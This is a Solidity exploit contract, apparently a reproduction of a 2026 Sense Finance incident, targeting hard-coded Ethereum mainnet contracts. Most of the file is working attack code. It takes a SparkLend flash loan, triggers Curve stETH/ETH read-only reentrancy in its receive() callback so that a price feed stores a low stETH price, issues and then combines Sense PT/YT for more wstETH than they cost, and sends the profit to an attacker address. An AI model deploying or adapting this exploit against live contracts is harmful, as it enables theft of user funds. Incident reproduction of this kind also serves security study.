// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

// Playground reproduction of the 2026-12-28 Sense Finance incident (Ethereum).
// Same calls as the Foundry suite, with no cheats: a SparkLend flash loan of WETH
// and wstETH supplies all the working capital, so the contract starts empty and
// the wstETH/WETH left after the loan is repaid is the profit.
//
// The Sense wstETH adapter's scale is safe_price_value() * getPooledEthByShares(1 ether).
// safe_price_value is the last price stored by anyone calling update_safe_price(), which
// accepts get_dy of the Curve stETH/ETH pool within 5% of Lido's oracle price. While remove_liquidity is sending
// ETH out, the pool is mid-update of its own balances (read-only reentrancy), so a
// price stored from inside that ETH receive() callback is too low (0.9583 vs 0.999).
// The attacker stores the low price, issues PT/YT at the normal scale, stores the low
// price again, and combines: the same PT/YT redeem for MORE wstETH than they cost.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IWstETH is IERC20 {
    function wrap(uint256) external returns (uint256);
    function unwrap(uint256) external returns (uint256);
}

interface ICurvePool {
    function add_liquidity(uint256[2] calldata amounts, uint256 minMint) external payable returns (uint256);
    function remove_liquidity(uint256 amount, uint256[2] calldata minAmounts) external returns (uint256[2] memory);
    function exchange(int128 i, int128 j, uint256 dx, uint256 minDy) external payable returns (uint256);
}

interface ISafePriceFeed {
    function update_safe_price() external returns (uint256);
    function safe_price_value() external view returns (uint256);
}

interface IPeriphery {
    function sponsorSeries(address adapter, uint256 maturity, bool withPool) external returns (address pt, address yt);
}

interface IDivider {
    function issue(address adapter, uint256 maturity, uint256 uBal) external returns (uint256);
    function combine(address adapter, uint256 maturity, uint256 uBal) external returns (uint256);
}

interface ILendingPool {
    function flashLoan(
        address receiver,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

IWETH constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20 constant STETH = IERC20(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
IWstETH constant WSTETH = IWstETH(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0);
ICurvePool constant CURVE = ICurvePool(0xDC24316b9AE028F1497c275EB9192a3Ea0f67022);
ISafePriceFeed constant FEED = ISafePriceFeed(0xAb55Bf4DfBf469ebfe082b7872557D1F87692Fe6);
IPeriphery constant PERIPHERY = IPeriphery(0xAe90a191999DfA22d42c2D704f4712D6eb3cB0B3);
IDivider constant DIVIDER = IDivider(0x86bA3E96Be68563E41c2f5769F1AF9fAf758e6E0);
ILendingPool constant SPARK = ILendingPool(0xC13e21B648A5Ee794902342038FF3aDAB66BE987);
address constant ADAPTER = 0x36c744Dd2916E9E04173Bee9d93D554f955a999d;
uint256 constant MATURITY = 1_801_440_000;

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;

    uint256 constant FLASH_WETH = 0x13bf413985fd42fb77d5;
    uint256 constant FLASH_WSTETH = 0x1efa8fd61e286e3b0f97;
    uint256 constant SPONSOR_STAKE = 0.25 ether;

    function run() external payable {
        address[] memory assets = new address[](2);
        (assets[0], assets[1]) = (address(WETH), address(WSTETH));
        uint256[] memory amounts = new uint256[](2);
        (amounts[0], amounts[1]) = (FLASH_WETH, FLASH_WSTETH);
        SPARK.flashLoan(address(this), assets, amounts, new uint256[](2), address(this), "", 0);

        WSTETH.transfer(ATTACKER, WSTETH.balanceOf(address(this)));
        WETH.transfer(ATTACKER, WETH.balanceOf(address(this)));
    }

    function executeOperation(
        address[] calldata,
        uint256[] calldata,
        uint256[] calldata,
        address,
        bytes calldata
    ) external returns (bool) {
        require(msg.sender == address(SPARK));
        WETH.approve(address(SPARK), type(uint256).max);
        WSTETH.approve(address(SPARK), type(uint256).max);
        WSTETH.approve(address(DIVIDER), type(uint256).max);
        WETH.approve(address(PERIPHERY), SPONSOR_STAKE);
        STETH.approve(address(CURVE), type(uint256).max);
        STETH.approve(address(WSTETH), type(uint256).max);

        WETH.withdraw(FLASH_WETH - SPONSOR_STAKE);
        WSTETH.unwrap(0x1ef99fbd40b2d7b6b3c7);

        // Step 1: store the stale-low stETH price via Curve read-only reentrancy.
        distort(0x13bf3dbdcad1b45bf7d5, 0x26d17f65170561e971bd);

        // Step 2: sponsor a new series (0.25 WETH stake), then store the NORMAL price.
        PERIPHERY.sponsorSeries(ADAPTER, MATURITY, false);
        FEED.update_safe_price();

        // Step 3: issue PT/YT with wstETH valued at the normal scale.
        uint256 pt = DIVIDER.issue(ADAPTER, MATURITY, 0xf018dd7596845bd0);

        // Step 4: store the stale-low price again, then combine — the same PT/YT
        //         redeem for MORE wstETH (17.99) than they cost to issue (17.30).
        distort(address(this).balance, STETH.balanceOf(address(this)));
        DIVIDER.combine(ADAPTER, MATURITY, pt);

        // Step 5: repay. ETH and stETH go back to WETH/wstETH; the WETH shortfall is
        //         covered by selling stETH through Curve. The surplus is the profit.
        WETH.deposit{value: address(this).balance}();
        WSTETH.wrap(STETH.balanceOf(address(this)));
        WSTETH.unwrap(0x02e5465b950f3858);
        CURVE.exchange(1, 0, STETH.balanceOf(address(this)), 0);
        WETH.deposit{value: address(this).balance}();
        return true;
    }

    // add_liquidity then remove_liquidity: the remove_liquidity ETH payout re-enters
    // this contract's receive() while the pool's balances are mid-update.
    function distort(uint256 ethAmount, uint256 stEthAmount) internal {
        uint256 lp = CURVE.add_liquidity{value: ethAmount}([ethAmount, stEthAmount], 0);
        CURVE.remove_liquidity(lp, [uint256(0), 0]);
    }

    receive() external payable {
        // VULN: the Curve pool pays ETH here mid-remove_liquidity; the feed reads the
        // pool's not-yet-settled balances and stores a price that is too low.
        if (msg.sender == address(CURVE) && msg.value > 1000 ether) FEED.update_safe_price();
    }
}
